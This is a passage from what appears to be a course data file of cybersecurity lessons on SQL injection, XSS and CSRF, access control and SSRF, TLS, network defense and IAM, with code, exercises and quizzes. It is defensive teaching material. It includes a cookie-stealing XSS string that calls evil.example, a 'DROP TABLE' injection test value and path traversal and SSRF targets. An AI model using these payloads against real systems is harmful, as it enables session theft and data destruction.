        hint: 'Use `db.execute("SELECT email FROM users WHERE name = ?", (name,)).fetchone()`; it returns a tuple or `None`.',
        solution: `def find_email(db, name):
    row = db.execute("SELECT email FROM users WHERE name = ?", (name,)).fetchone()
    return row[0] if row else None`,
      },
      {
        type: 'exercise',
        id: 'page-size',
        title: 'Validate a page size',
        prompt: 'A query string gives `size` as text. Return it as an `int` when it is made of digits only and between 1 and 100. Otherwise return the default `20`.',
        starter: `def page_size(size):
    # your code here
    pass`,
        tests: `assert page_size("50") == 50
assert page_size("100") == 100
assert page_size("0") == 20
assert page_size("101") == 20
assert page_size("10; DROP TABLE users") == 20
assert page_size("") == 20
assert page_size("-5") == 20`,
        hint: '`size.isdigit()` is false for `""` and `"-5"`; check it before calling `int`.',
        solution: `def page_size(size):
    if size.isdigit() and 1 <= int(size) <= 100:
        return int(size)
    return 20`,
      },
      {
        type: 'quiz',
        items: [
          { question: 'Why does a parameterized query stop SQL injection?', answer: 'The SQL and the values are sent separately, so the database never reads a value as part of the SQL code.' },
          { question: 'A user can choose the column to sort by. Can you pass it as a ? parameter?', answer: 'No, placeholders only work for values. Check the column against a fixed allow list instead.' },
        ],
      },
    ],
    furtherReading: [
      { label: 'OWASP: SQL Injection Prevention Cheat Sheet', url: 'https://cheatsheetseries.owasp.org/cheatsheets/SQL_Injection_Prevention_Cheat_Sheet.html' },
      { label: 'OWASP Top 10:2025: A05 Injection', url: 'https://owasp.org/Top10/2025/A05_2025-Injection/' },
      { label: 'Python docs: sqlite3 placeholders', url: 'https://docs.python.org/3/library/sqlite3.html#sqlite3-placeholders' },
      { label: 'OWASP: Input Validation Cheat Sheet', url: 'https://cheatsheetseries.owasp.org/cheatsheets/Input_Validation_Cheat_Sheet.html' },
    ],
  },
  {
    id: 'cyber-xss-csrf',
    title: 'XSS and CSRF',
    summary:
      'Two classic browser attacks. In XSS the attacker’s script runs inside your page; in CSRF another site makes the user’s browser send a request to yours. Learn how each works and the standard defenses: output encoding, CSP, SameSite cookies and CSRF tokens.',
    minutes: 45,
    videos: [
      { label: 'Computerphile: Cracking Websites with Cross Site Scripting', url: 'https://www.youtube.com/watch?v=L5l9lSnNMxg' },
      { label: 'Computerphile: Cross Site Request Forgery', url: 'https://www.youtube.com/watch?v=vRBihr41JTo' },
    ],
    blocks: [
      {
        type: 'text',
        md: md(
          '## XSS: someone else’s script in your page',
          '[[xss|Cross-site scripting]] is injection into HTML. A comment like `<script>…</script>` is saved and shown to every visitor (stored XSS), or comes back from a search URL (reflected XSS). The script runs as your site, so it can read the page, act as the user and steal tokens that JavaScript can reach.',
        ),
      },
      {
        type: 'code',
        id: 'escape-html',
        caption: 'Escaping turns < > " & into harmless text, so the browser shows the comment instead of running it.',
        code: `import html

comment = '<script>fetch("https://evil.example/?c=" + document.cookie)</script>'
print(f"<p>{comment}</p>"[:26])               # <p><script>fetch("https://
print(f"<p>{html.escape(comment)}</p>"[:29])  # <p>&lt;script&gt;fetch(&quot;`,
      },
      {
        type: 'text',
        md: md(
          '## Defenses against XSS',
          '[[output encoding|Encode output]] for the place it goes: HTML text, an attribute, a URL or JavaScript each need their own encoding. Frameworks like React escape text for you, so the danger is the escape hatches, like `dangerouslySetInnerHTML` with unsanitized HTML. Add a [[content security policy|Content Security Policy]] header that only allows your own scripts, and keep session cookies `HttpOnly`.',
        ),
      },
      {
        type: 'text',
        md: md(
          '## CSRF: a request the user did not mean',
          'Browsers add your cookies to every request to your site, even when another site starts it. On `evil.example`, a hidden form can POST to `bank.example/transfer`, and the bank sees a logged-in user. That is [[csrf|cross-site request forgery]]: the attacker cannot read the answer, but the transfer happens.',
        ),
      },
      {
        type: 'text',
        md: md(
          '## Defenses against CSRF',
          '`SameSite=Lax` or `Strict` cookies stop most cross-site sending. A **CSRF token**, a random value stored in the session and put in each form, proves the form came from your page, because another site cannot read it. Never change data on `GET`. Many frameworks (Django, Rails, Spring) have CSRF protection built in: keep it on.',
        ),
      },
      {
        type: 'code',
        id: 'csrf-token',
        caption: 'The synchronizer token pattern: compare the form’s token with the one in the session, in constant time.',
        code: `import hmac
import secrets

session = {"user": "an", "csrf": secrets.token_urlsafe(32)}    # stored on the server at login

def transfer_allowed(method, form_token):
    if method == "GET":
        return False                                          # GET must never change anything
    return hmac.compare_digest(session["csrf"], form_token or "")

print(transfer_allowed("POST", session["csrf"]))   # True: the form came from our own page
print(transfer_allowed("POST", None))              # False: evil.example cannot read the token
print(transfer_allowed("GET", session["csrf"]))    # False`,
      },
      {
        type: 'callout',
        tone: 'compare',
        md: '**React / Vue / Angular** escape text by default; the risky parts are `dangerouslySetInnerHTML`, `v-html` and Angular’s `bypassSecurityTrust…`. **Django** templates escape by default and have `{% csrf_token %}`. **Express** has no built-in CSRF protection, so you add it. **Go**’s `html/template` escapes by context, while `text/template` does not escape at all.',
      },
      {
        type: 'callout',
        tone: 'interview',
        md: '“What is the difference between XSS and CSRF?” In XSS the attacker’s code runs **inside** your site, so it can do anything the user can. In CSRF the attacker’s site only makes the browser **send** a request with the user’s cookies; it cannot read the answer. XSS: encode output, CSP. CSRF: SameSite cookies, CSRF tokens, no changes on GET.',
      },
      {
        type: 'exercise',
        id: 'render-comment',
        title: 'Show a comment safely',
        prompt: 'Return the HTML `<li><b>NAME</b>: TEXT</li>` for a comment, with both `name` and `text` escaped by `html.escape`.',
        starter: `import html

def render_comment(name, text):
    # your code here
    pass`,
        tests: `assert render_comment("an", "hello") == "<li><b>an</b>: hello</li>"
assert render_comment("<i>x</i>", "a & b") == "<li><b>&lt;i&gt;x&lt;/i&gt;</b>: a &amp; b</li>"
assert "<script>" not in render_comment("bot", "<script>alert(1)</script>")`,
        hint: 'Build the string with an f-string and call `html.escape(...)` on each value.',
        solution: `import html

def render_comment(name, text):
    return f"<li><b>{html.escape(name)}</b>: {html.escape(text)}</li>"`,
      },
      {
        type: 'exercise',
        id: 'check-origin',
        title: 'Check the Origin header',
        prompt: 'For requests that change data, browsers send an `Origin` header like `"https://shop.example"`. Return `True` only when `method` is not `"GET"` or `"HEAD"` **and** `origin` is in the set `allowed`. A missing origin (`None`) is not allowed.',
        starter: `def write_allowed(method, origin, allowed):
    # your code here
    pass`,
        tests: `A = {"https://shop.example"}
assert write_allowed("POST", "https://shop.example", A) is True
assert write_allowed("POST", "https://evil.example", A) is False
assert write_allowed("POST", None, A) is False
assert write_allowed("GET", "https://shop.example", A) is False
assert write_allowed("DELETE", "https://shop.example", A) is True`,
        hint: 'Two conditions joined with `and`: `method not in ("GET", "HEAD")` and `origin in allowed`.',
        solution: `def write_allowed(method, origin, allowed):
    return method not in ("GET", "HEAD") and origin in allowed`,
      },
      {
        type: 'quiz',
        items: [
          { question: 'A React app shows comments with {comment.text}. Is it open to XSS?', answer: 'Not through that line: React escapes text. It becomes risky with dangerouslySetInnerHTML or unchecked URLs.' },
          { question: 'Why can’t evil.example simply copy the CSRF token into its fake form?', answer: 'The browser does not let one site read another site’s pages, so it never sees the token.' },
        ],
      },
    ],
    furtherReading: [
      { label: 'OWASP: Cross Site Scripting Prevention Cheat Sheet', url: 'https://cheatsheetseries.owasp.org/cheatsheets/Cross_Site_Scripting_Prevention_Cheat_Sheet.html' },
      { label: 'OWASP: CSRF Prevention Cheat Sheet', url: 'https://cheatsheetseries.owasp.org/cheatsheets/Cross-Site_Request_Forgery_Prevention_Cheat_Sheet.html' },
      { label: 'MDN: Content Security Policy', url: 'https://developer.mozilla.org/en-US/docs/Web/HTTP/Guides/CSP' },
      { label: 'Python docs: html.escape', url: 'https://docs.python.org/3/library/html.html#html.escape' },
    ],
  },
  {
    id: 'cyber-access-control',
    title: 'Broken access control and SSRF',
    summary:
      'The number one risk in the OWASP Top 10:2025. Learn to check on the server, for every request, that this user may touch this object, how path traversal escapes a folder, and how SSRF turns your own server into a tool for reaching internal systems.',
    minutes: 45,
    videos: [{ label: 'Rana Khalil: Server-Side Request Forgery (SSRF)', url: 'https://www.youtube.com/watch?v=ih5R_c16bKc' }],
    blocks: [
      {
        type: 'text',
        md: md(
          '## Check every object, every time',
          'Logging in says **who** the user is. Access control decides **what** they may do. The most common bug is an [[idor|IDOR]]: `/orders/1001` works for its owner, and changing it to `/orders/1002` shows someone else’s order. Broken access control is A01 in OWASP’s Top 10:2025.',
        ),
      },
      {
        type: 'code',
        id: 'check-owner',
        caption: 'Look up the object, then check the owner on the server. Answer the same way for “missing” and “not yours”.',
        code: `ORDERS = {1001: {"owner": "an", "total": 40}, 1002: {"owner": "binh", "total": 900}}

def get_order(user, order_id):
    order = ORDERS.get(order_id)
    if order is None or order["owner"] != user:     # same answer for "missing" and "not yours"
        return "404 Not Found"
    return order

print(get_order("an", 1001))   # {'owner': 'an', 'total': 40}
print(get_order("an", 1002))   # 404 Not Found`,
      },
      {
        type: 'text',
        md: md(
          '## Rules that prevent most bugs',
          '**Deny by default**: a route without a rule is closed. Check rights in the API, not by hiding buttons. Never trust ids, prices or roles sent by the client: take the user from the session, and do not let a profile update set fields like `role` ([[mass assignment]]). Random ids (UUIDs) make guessing harder, but they are not a replacement for the check.',
        ),
      },
      {
        type: 'text',
        md: md(
          '## Path traversal',
          'When a file name comes from the user, `../` climbs out of the folder: `../../etc/passwd`. Resolve the full path and check that it is still **inside** the allowed folder, or better, store files under ids you choose and never use the user’s name as a path.',
        ),
      },
      {
        type: 'code',
        id: 'safe-path',
        caption: 'resolve() removes the ../ parts; is_relative_to() checks the result is still under the base folder.',
        code: `from pathlib import Path

BASE = Path("/srv/uploads").resolve()

def safe_path(name):
    path = (BASE / name).resolve()
    return path if path.is_relative_to(BASE) else None

print(safe_path("an/photo.png") is not None)   # True
print(safe_path("../../etc/passwd"))           # None`,
      },
      {
        type: 'text',
        md: md(
          '## SSRF: your server fetches for the attacker',
          'Features like “import from URL” or link previews make your server fetch a URL the user gives. With [[ssrf|server-side request forgery]] the attacker asks for `http://127.0.0.1/admin` or the cloud metadata address `169.254.169.254`, which your server can reach and the internet cannot. OWASP 2025 counts SSRF under A01.',
        ),
      },
      {
        type: 'code',
        id: 'block-internal',
        caption: 'Resolve the host first, then refuse any address that is not public. ipaddress is in the standard library.',
        code: `import ipaddress

def may_fetch(ip):
    return ipaddress.ip_address(ip).is_global      # blocks loopback, private and link-local

for ip in ["8.8.8.8", "127.0.0.1", "10.0.0.5", "169.254.169.254"]:
    print(ip, may_fetch(ip))
# 8.8.8.8 True
# 127.0.0.1 False
# 10.0.0.5 False
# 169.254.169.254 False`,
      },
      {
        type: 'text',
        md: md(
          '## Defending against SSRF',
          'Best: an allow list of the few hosts the feature needs. Otherwise check the **resolved** IP (not only the name), allow only `http`/`https`, do not follow redirects blindly, and block outgoing traffic to internal networks at the firewall too. On AWS, require IMDSv2, which needs a session token that a simple forged request does not have.',
        ),
      },
      {
        type: 'callout',
        tone: 'compare',
        md: '**Spring Security**: `@PreAuthorize` and method security. **Django**: permissions plus `get_object_or_404(Order, id=id, owner=request.user)`. **Rails**: `current_user.orders.find(id)` scopes the query to the owner. **Express**: no built-in model, so write middleware. The safest pattern in any language is to query **through** the user, so other people’s rows are never loaded.',
      },
      {
        type: 'callout',
        tone: 'interview',
        md: '“How would you build a link preview feature safely?” Treat it as SSRF risk. Allow only http/https, resolve the host and refuse private, loopback and link-local addresses, re-check after each redirect, set short timeouts and a size limit, run the fetcher in a network zone that cannot reach internal services, and never return raw responses to the user.',
      },
      {
        type: 'exercise',
        id: 'can-edit',
        title: 'Who may edit this document?',
        prompt: '`doc` is a dict with `owner` and `editors` (a list). `user` is a dict with `name` and `role`. Return `True` when the user is an `"admin"`, the owner, or in `editors`. Everyone else gets `False`.',
        starter: `def can_edit(user, doc):
    # your code here
    pass`,
        tests: `DOC = {"owner": "an", "editors": ["binh"]}
assert can_edit({"name": "an", "role": "member"}, DOC) is True
assert can_edit({"name": "binh", "role": "member"}, DOC) is True
assert can_edit({"name": "chi", "role": "member"}, DOC) is False
assert can_edit({"name": "dung", "role": "admin"}, DOC) is True
assert can_edit({"name": "chi", "role": "member"}, {"owner": "an", "editors": []}) is False`,
        hint: 'Three conditions joined with `or`.',
        solution: `def can_edit(user, doc):
    return user["role"] == "admin" or user["name"] == doc["owner"] or user["name"] in doc["editors"]`,
      },
      {
        type: 'exercise',
        id: 'safe-url',
        title: 'A first SSRF check',
        prompt: '`url` is the URL a user gave and `resolved_ip` is the IP its host resolves to. Return `True` only when the URL starts with `"http://"` or `"https://"` and the IP is public (`ipaddress.ip_address(ip).is_global`).',
        starter: `import ipaddress

def may_fetch(url, resolved_ip):
    # your code here
    pass`,
        tests: `assert may_fetch("https://news.example/a", "8.8.8.8") is True
assert may_fetch("https://news.example/a", "127.0.0.1") is False
assert may_fetch("http://metadata", "169.254.169.254") is False
assert may_fetch("file:///etc/passwd", "8.8.8.8") is False
assert may_fetch("https://intranet.example", "10.1.2.3") is False`,
        hint: '`url.startswith(("http://", "https://"))` accepts a tuple.',
        solution: `import ipaddress

def may_fetch(url, resolved_ip):
    return url.startswith(("http://", "https://")) and ipaddress.ip_address(resolved_ip).is_global`,
      },
      {
        type: 'quiz',
        items: [
          { question: 'The order page hides the “view” button for other users’ orders. Is that access control?', answer: 'No. Anyone can call the URL directly. The server must check that the order belongs to the user on every request.' },
          { question: 'Why is 169.254.169.254 a favorite SSRF target in the cloud?', answer: 'It is the instance metadata service, reachable only from inside the server, and it can hand out credentials.' },
        ],
      },
    ],
    furtherReading: [
      { label: 'OWASP Top 10:2025: A01 Broken Access Control', url: 'https://owasp.org/Top10/2025/A01_2025-Broken_Access_Control/' },
      { label: 'OWASP: IDOR Prevention Cheat Sheet', url: 'https://cheatsheetseries.owasp.org/cheatsheets/Insecure_Direct_Object_Reference_Prevention_Cheat_Sheet.html' },
      { label: 'OWASP: SSRF Prevention Cheat Sheet', url: 'https://cheatsheetseries.owasp.org/cheatsheets/Server_Side_Request_Forgery_Prevention_Cheat_Sheet.html' },
      { label: 'AWS: Instance Metadata Service (IMDSv2)', url: 'https://docs.aws.amazon.com/AWSEC2/latest/UserGuide/configuring-instance-metadata-service.html' },
    ],
  },
  {
    id: 'cyber-tls-mitm',
    title: 'TLS and man-in-the-middle attacks',
    summary:
      'TLS only protects you when the certificate check is on. Learn where a man in the middle can sit, what TLS stops and what it cannot, the code mistakes that switch protection off, and how HSTS stops attackers from downgrading a site to plain HTTP.',
    minutes: 40,
    videos: [{ label: 'Computerphile: Man in the Middle Attacks & Superfish', url: 'https://www.youtube.com/watch?v=-enHfpHMBo4' }],
    blocks: [
      {
        type: 'text',
        md: md(
          '## Where the man in the middle sits',
          'In a [[man in the middle]] attack, someone between you and the server reads or changes the traffic: a fake Wi-Fi hotspot with the café’s name, a hacked router, a poisoned DNS answer that points `bank.example` at the wrong IP. TLS (from the networking lesson) is the answer, but only if both its checks work: the chain of trust **and** the name.',
        ),
      },
      {
        type: 'text',
        md: md(
          '## Code that turns TLS off',
          'Most real MITM bugs are in code, not in TLS itself: `requests.get(url, verify=False)`, `InsecureSkipVerify: true` in Go, `rejectUnauthorized: false` in Node, or a Java `TrustManager` that accepts everything. Each one makes the client accept **any** certificate, including the attacker’s. Python’s default context has the safe settings.',
        ),
      },
      {
        type: 'code',
        id: 'ssl-context',
        caption: 'The default context checks the chain and the name and refuses anything older than TLS 1.2.',
        code: `import ssl

safe = ssl.create_default_context()
print(safe.check_hostname, safe.verify_mode == ssl.CERT_REQUIRED)   # True True
print(safe.minimum_version.name)                                    # TLSv1_2

unsafe = ssl._create_unverified_context()      # what verify=False does under the hood
print(unsafe.check_hostname, unsafe.verify_mode == ssl.CERT_NONE)   # False True`,
      },
      {
        type: 'text',
        md: md(
          '## SSL stripping and HSTS',
          'If a user types `shop.example`, the first request may go over plain HTTP, and an attacker can keep the user on HTTP and talk HTTPS to the shop: SSL stripping. [[hsts|HSTS]] fixes it: the header `Strict-Transport-Security: max-age=31536000; includeSubDomains` tells the browser to use only HTTPS for that site for a year. Roll out `max-age` in steps, because a broken subdomain stays unreachable.',
        ),
      },
      {
        type: 'code',
        id: 'parse-hsts',
        caption: 'An HSTS header is a list of directives separated by semicolons.',
        code: `def parse_hsts(header):
    result = {}
    for part in header.split(";"):
        name, _, value = part.strip().partition("=")
        result[name.lower()] = value or True
    return result

print(parse_hsts("max-age=31536000; includeSubDomains"))
# {'max-age': '31536000', 'includesubdomains': True}`,
      },
      {
        type: 'text',
        md: md(
          '## Inside your own network',
          'Traffic between your own services can be attacked too, so encrypt it as well. With [[mutual tls|mutual TLS]] both sides show certificates, so a service knows which other service is calling. Mobile apps can **pin** the expected certificate or key, but a pinned app breaks when the certificate changes. OWASP, Android and Apple advise most apps to rely on normal TLS checks and avoid pinning.',
        ),
      },
      {
        type: 'callout',
        tone: 'compare',
        md: '**Python** `requests`: `verify=True` by default; **Node.js**: `rejectUnauthorized: true` by default; **Go**: `InsecureSkipVerify` is `false` by default; **Java**: HTTPS checks by default. Every language is safe until someone turns the check off “just for testing”. Fix a certificate error by fixing the certificate or adding the right CA, never by disabling verification.',
      },
      {
        type: 'callout',
        tone: 'interview',
        md: '“Our app works on office Wi-Fi but users on public Wi-Fi could be attacked. What do you check?” TLS everywhere with the certificate check on (search the code for verify=False and similar flags), HTTPS redirects plus HSTS with includeSubDomains, Secure cookies, TLS 1.2 or newer, and encrypted traffic between internal services too.',
      },
      {
        type: 'exercise',
        id: 'hostname-match',
        title: 'Does the certificate name match?',
        prompt: 'Return `True` when `host` matches the certificate name `pattern`. A pattern may start with `*.`, which matches **exactly one** label: `*.shop.example` matches `api.shop.example` but not `shop.example` or `a.b.shop.example`. Compare without case.',
        starter: `def name_matches(pattern, host):
    # your code here
    pass`,
        tests: `assert name_matches("shop.example", "shop.example") is True
assert name_matches("shop.example", "SHOP.example") is True
assert name_matches("*.shop.example", "api.shop.example") is True
assert name_matches("*.shop.example", "shop.example") is False
assert name_matches("*.shop.example", "a.b.shop.example") is False
assert name_matches("shop.example", "evil-shop.example") is False`,
        hint: 'Lowercase both. For a wildcard, split the host at the first dot with `host.partition(".")` and compare the rest with `pattern[2:]`.',
        solution: `def name_matches(pattern, host):
    pattern, host = pattern.lower(), host.lower()
    if pattern.startswith("*."):
        first, _, rest = host.partition(".")
        return bool(first) and rest == pattern[2:]
    return pattern == host`,
      },
      {
        type: 'exercise',
        id: 'hsts-check',
        title: 'Is HSTS strong enough?',
        prompt: 'Return `True` when the HSTS `header` has a `max-age` of at least `min_age` seconds **and** `includeSubDomains` (any case). Directives are separated by `;` and may have spaces.',
        starter: `def hsts_ok(header, min_age):
    # your code here
    pass`,
        tests: `assert hsts_ok("max-age=31536000; includeSubDomains", 31536000) is True
assert hsts_ok("max-age=300; includeSubDomains", 31536000) is False
assert hsts_ok("max-age=63072000", 31536000) is False
assert hsts_ok("includesubdomains;max-age=31536000;preload", 31536000) is True
assert hsts_ok("", 1) is False`,
        hint: 'Split on `";"`, strip and lowercase each part, then look for `includesubdomains` and a part that starts with `max-age=`.',
        solution: `def hsts_ok(header, min_age):
    parts = [p.strip().lower() for p in header.split(";")]
    ages = [int(p[8:]) for p in parts if p.startswith("max-age=") and p[8:].isdigit()]
    return "includesubdomains" in parts and bool(ages) and ages[0] >= min_age`,
      },
      {
        type: 'quiz',
        items: [
          { question: 'A developer adds verify=False to fix a certificate error in production. What is the risk?', answer: 'The client now accepts any certificate, so anyone in the middle can read and change the traffic.' },
          { question: 'What attack does HSTS stop?', answer: 'SSL stripping: keeping a user on plain HTTP. With HSTS the browser refuses to use HTTP for that site.' },
        ],
      },
    ],
    furtherReading: [
      { label: 'OWASP: Transport Layer Security Cheat Sheet', url: 'https://cheatsheetseries.owasp.org/cheatsheets/Transport_Layer_Security_Cheat_Sheet.html' },
      { label: 'MDN: Strict-Transport-Security', url: 'https://developer.mozilla.org/en-US/docs/Web/HTTP/Reference/Headers/Strict-Transport-Security' },
      { label: 'Python docs: ssl.create_default_context', url: 'https://docs.python.org/3/library/ssl.html#ssl.create_default_context' },
      { label: 'OWASP: Pinning Cheat Sheet', url: 'https://cheatsheetseries.owasp.org/cheatsheets/Pinning_Cheat_Sheet.html' },
    ],
  },
  {
    id: 'cyber-network-defense',
    title: 'Firewalls, DNS and network defense',
    summary:
      'Network defense decides who can reach what. Learn default-deny firewall rules, which ports should never face the internet, how DNS is attacked and abused, and how services survive a flood of traffic (DDoS).',
    minutes: 40,
    videos: [
      { label: 'PowerCert: What is a Firewall?', url: 'https://www.youtube.com/watch?v=kDEX1HXybrU' },
      { label: 'Computerphile: DNS Cache Poisoning', url: 'https://www.youtube.com/watch?v=7MT1F0O3_Yw' },
    ],
    blocks: [
      {
        type: 'text',
        md: md(
          '## Firewalls: default deny',
          'A [[firewall]] checks each connection against a list of rules and lets through only what is allowed. The safe default is **deny everything**, then open only what the service needs: 443 for the website, SSH only from the office or a VPN. Cloud “security groups” are the same idea.',
        ),
      },
      {
        type: 'code',
        id: 'firewall-rules',
        caption: 'Rules are checked in order; the first match wins, and no match means deny.',
        code: `RULES = [
    ("allow", 443, "any"),            # HTTPS from anywhere
    ("allow", 22, "10.0.0.0/8"),      # SSH only from the office network
]

def decide(port, source_is_office):
    for action, rule_port, source in RULES:
        if rule_port == port and (source == "any" or source_is_office):
            return action
    return "deny"                     # default deny: anything not listed is blocked

print(decide(443, False))   # allow
print(decide(22, False))    # deny
print(decide(5432, True))   # deny: the database port is never open`,
      },
      {
        type: 'text',
        md: md(
          '## Ports that should never face the internet',
          'Databases (5432 PostgreSQL, 3306 MySQL, 27017 MongoDB, 6379 Redis), admin panels and remote desktop (3389) belong on a private network. Bots scan every public IP all day, and an open database with a weak or no password is found quickly. Reach them through a VPN or a bastion host, and split the network into zones so one hacked server cannot reach everything ([[network segmentation]]).',
        ),
      },
      {
        type: 'text',
        md: md(
          '## Attacks on DNS',
          'If an attacker can change DNS answers, users go to the wrong server: [[dns spoofing|DNS spoofing]] or cache poisoning. **DNSSEC** signs DNS records so resolvers can detect fakes, and DNS over HTTPS (DoH) hides lookups from the local network. TLS still saves you if the certificate check is on, because the fake server has no valid certificate for the name.',
        ),
      },
      {
        type: 'text',
        md: md(
          '## DNS as a hidden channel',
          'Malware often “phones home” through DNS, because DNS is allowed almost everywhere. It hides data in long, random-looking subdomains like `q8xz3kf0p2v9w7m1t4ry6bn5.evil.example`. Defenders log DNS queries and look for names that are unusually long or random. Randomness can be measured with Shannon entropy.',
        ),
      },
      {
        type: 'code',
        id: 'dns-entropy',
        caption: 'Normal labels repeat letters and score low; random ones score high. A simple signal, not proof.',
        code: `import math
from collections import Counter

def entropy(text):
    counts = Counter(text)
    return sum(-c / len(text) * math.log2(c / len(text)) for c in counts.values())

for label in ["www", "mail", "q8xz3kf0p2v9w7m1t4ry6bn5"]:
    print(label, round(entropy(label), 2))
# www 0.0
# mail 2.0
# q8xz3kf0p2v9w7m1t4ry6bn5 4.58`,
      },
      {
        type: 'text',
        md: md(
          '## Surviving a flood: DDoS',
          'In a [[ddos|DDoS]] attack, thousands of machines send traffic at once to fill your bandwidth or exhaust your servers. You cannot win it alone at your own servers: put a CDN or a DDoS protection service in front (Cloudflare, AWS Shield), hide the real server IPs, [[rate limiting|rate limit]] expensive endpoints, and autoscale behind it.',
        ),
      },
      {
        type: 'callout',
        tone: 'compare',
        md: 'On a Linux server, **nftables** / **iptables** (or `ufw` on Ubuntu) set host firewall rules. On **AWS** you use security groups and network ACLs, on **Azure** network security groups, on **GCP** VPC firewall rules. Different tools, same rule: default deny, open the fewest ports, from the fewest sources.',
      },
      {
        type: 'callout',
        tone: 'interview',
        md: '“How would you lay out the network for a web app with a database?” Only the load balancer is public, on 443 (and 80 redirecting to HTTPS). App servers sit in a private subnet and accept traffic only from the load balancer. The database is in another private subnet, reachable only from the app servers on its port. Admin access goes through a VPN or bastion, and outgoing traffic is limited too.',
      },
      {
        type: 'exercise',
        id: 'risky-rules',
        title: 'Find risky firewall rules',
        prompt: 'Each rule is `(port, source)`. Return the sorted list of ports that are open to the whole internet (`source == "0.0.0.0/0"`) and are in `SENSITIVE`.',
        starter: `SENSITIVE = {22, 3306, 3389, 5432, 6379, 27017}

def risky_ports(rules):
    # your code here
    pass`,
        tests: `R = [(443, "0.0.0.0/0"), (22, "0.0.0.0/0"), (5432, "10.0.0.0/8"), (6379, "0.0.0.0/0"), (22, "0.0.0.0/0")]
assert risky_ports(R) == [22, 6379]
assert risky_ports([(443, "0.0.0.0/0"), (80, "0.0.0.0/0")]) == []
assert risky_ports([]) == []`,
        hint: 'Use a set comprehension to drop duplicates, then `sorted(...)`.',
        solution: `SENSITIVE = {22, 3306, 3389, 5432, 6379, 27017}

def risky_ports(rules):
    return sorted({port for port, source in rules if source == "0.0.0.0/0" and port in SENSITIVE})`,
      },
      {
        type: 'exercise',
        id: 'first-match',
        title: 'A first-match firewall',
        prompt: 'Each rule is `(action, port)` where `port` may be `"*"` for any port. Return the action of the **first** rule that matches `port`, or `"deny"` when none does.',
        starter: `def decide(rules, port):
    # your code here
    pass`,
        tests: `R = [("deny", 23), ("allow", 443), ("allow", "*")]
assert decide(R, 443) == "allow"
assert decide(R, 23) == "deny"
assert decide(R, 8080) == "allow"
assert decide([("allow", 443)], 22) == "deny"
assert decide([], 443) == "deny"`,
        hint: 'Loop over the rules and return as soon as `rule_port == port or rule_port == "*"`.',
        solution: `def decide(rules, port):
    for action, rule_port in rules:
        if rule_port == port or rule_port == "*":
            return action
    return "deny"`,
      },
      {
        type: 'quiz',
        items: [
          { question: 'Why should the database port not be open to 0.0.0.0/0, even with a strong password?', answer: 'Bots scan every public IP, and any bug or weak setting is then exploitable from the whole internet. Only the app servers need to reach it.' },
          { question: 'An attacker poisons DNS so shop.example points to their server. What still protects users?', answer: 'TLS with the certificate check on: the attacker has no valid certificate for shop.example, so the browser shows an error.' },
        ],
      },
    ],
    furtherReading: [
      { label: 'NIST glossary: Firewall', url: 'https://csrc.nist.gov/glossary/term/firewall' },
      { label: 'OWASP: Network Segmentation Cheat Sheet', url: 'https://cheatsheetseries.owasp.org/cheatsheets/Network_Segmentation_Cheat_Sheet.html' },
      { label: 'ICANN: DNSSEC, what is it and why is it important', url: 'https://www.icann.org/resources/pages/dnssec-what-is-it-why-important-2019-03-05-en' },
      { label: 'Wikipedia: DNS spoofing', url: 'https://en.wikipedia.org/wiki/DNS_spoofing' },
    ],
  },
  {
    id: 'cyber-least-privilege',
    title: 'Least privilege and IAM',
    summary:
      'In the cloud, attackers rarely break through the network: they steal a key and log in. Learn how IAM decides who can do what, how a policy is evaluated, why roles with short-lived credentials beat long-lived keys, and how to keep access small over time.',
    minutes: 40,
    videos: [
      { label: 'IBM Technology: Who Are You? Identity and Access Management', url: 'https://www.youtube.com/watch?v=5uNifnVlBy4' },
      { label: 'AWS re:Inforce 2022: Strategies for achieving least privilege', url: 'https://www.youtube.com/watch?v=j57tBC6U4kk' },
    ],
    blocks: [
      {
        type: 'text',
        md: md(
          '## Identity is the new perimeter',
          '[[iam|IAM]] (identity and access management) answers two questions for every request: **who are you** (authentication) and **are you allowed to do this** (authorization). Every person, service and machine gets its own identity. In the cloud, a stolen identity is often all an attacker needs, so the rule from the first lesson matters most here: [[least privilege]], only the access the job needs.',
        ),
      },
      {
        type: 'text',
        md: md(
          '## Policies: who can do what, on which resource',
          'An [[iam policy|IAM policy]] is a list of statements. Each one has an **effect** (Allow or Deny), an **action** such as `s3:GetObject` and a **resource** such as the files under `reports/`. AWS follows two rules: everything is **denied by default** (an implicit deny), and an **explicit Deny always wins** over any Allow. Google Cloud and Azure use the same default deny.',
        ),
      },
      {
        type: 'code',
        id: 'evaluate-policy',
        caption: 'A tiny policy checker. fnmatch compares a name with a pattern where * matches anything.',
        code: `from fnmatch import fnmatch

POLICY = [
    {"effect": "Allow", "action": "s3:GetObject", "resource": "reports/*"},
    {"effect": "Deny",  "action": "s3:*",         "resource": "reports/secret/*"},
]

def is_allowed(action, resource):
    allowed = False
    for s in POLICY:
        if fnmatch(action, s["action"]) and fnmatch(resource, s["resource"]):
            if s["effect"] == "Deny":
                return False          # an explicit deny always wins
            allowed = True
    return allowed                    # no matching allow means deny

print(is_allowed("s3:GetObject", "reports/2026.csv"))             # True
print(is_allowed("s3:DeleteObject", "reports/2026.csv"))          # False
print(is_allowed("s3:GetObject", "reports/secret/salaries.csv"))  # False`,
      },
      {
        type: 'text',
        md: md(
          '## Roles and short-lived credentials',
          'A long-lived access key (on AWS it starts with `AKIA`) works until someone deletes it, so a key left on a laptop or pushed to git is a common cause of cloud breaches. Prefer [[temporary credentials]]: a service takes on a **role** and receives credentials that expire, usually within an hour (AWS STS, Google service account impersonation, Azure managed identities). On a cloud server or function the platform hands them over, so there is no key to leak. People sign in through single sign-on with MFA instead of having their own keys.',
        ),
      },
      {
        type: 'text',
        md: md(
          '## Designing narrow access',
          'Start from the job: which actions, on which resources. Avoid `"Action": "*"` and `"Resource": "*"`. Give permissions to roles and groups, not to single people ([[rbac|RBAC]], role-based access control): when someone changes team, you move them between groups instead of editing ten policies. Keep production in a separate account from development, so a mistake in dev cannot touch customer data.',
        ),
      },
      {
        type: 'code',
        id: 'find-wildcards',
        caption: 'A first review step: list every Allow that uses a wildcard action or covers every resource.',
        code: `POLICIES = {
    "report-reader": [{"effect": "Allow", "action": "s3:GetObject", "resource": "reports/*"}],
    "deploy-bot":    [{"effect": "Allow", "action": "*", "resource": "*"}],
    "backup-job":    [{"effect": "Allow", "action": "s3:*", "resource": "backups/*"}],
}

for name, statements in POLICIES.items():
    for s in statements:
        if s["effect"] == "Allow" and (s["action"].endswith("*") or s["resource"] == "*"):
            print(name, s["action"], s["resource"])
# deploy-bot * *
# backup-job s3:* backups/*`,
      },
      {
        type: 'text',
        md: md(
          '## Reviewing access over time',
